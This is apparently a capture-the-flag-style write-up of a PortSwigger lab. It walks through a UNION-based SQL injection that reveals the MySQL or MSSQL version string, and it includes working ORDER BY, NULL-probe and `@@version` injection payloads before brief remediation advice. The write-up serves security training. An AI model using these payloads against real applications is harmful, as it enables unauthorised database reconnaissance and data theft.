# Lab: SQL Injection Attack, Querying the Database Type and Version on MySQL and Microsoft

**Category:** SQL Injection
**Difficulty:** Practitioner
**Lab link:** [SQL injection attack, querying the database type and version on MySQL and Microsoft](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-mysql-microsoft)

## Overview

The product category filter is vulnerable to SQL injection. The database is MySQL or Microsoft SQL Server. By using a UNION attack to inject `@@version`, the database version string is returned in the application response.

## Key Concepts

- **`@@version`:** A global variable in MySQL and MSSQL that returns the database version string.
- **UNION attack:** Appends a second SELECT to the original query. The injected SELECT must have the same number of columns as the original, with compatible types.
- **MySQL comment syntax:** MySQL requires a space after `--` (i.e. `-- -`) or uses `#` as an inline comment.

## Attack Flow

### Step 1 — Determine the number of columns

Inject into the category filter with ORDER BY probing:
```
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--  ← error means 2 columns
```

Or use NULL probing:
```
' UNION SELECT NULL,NULL-- -
```
No error → 2 columns.

### Step 2 — Find a text column

Both columns should accept text (the page renders product names):
```
' UNION SELECT 'a','b'-- -
```

### Step 3 — Inject @@version

```
' UNION SELECT @@version,NULL-- -
```

The database version string appears in the response — lab solved.

## Remediation

- Use parameterised queries.
- Do not expose database error messages to end users.
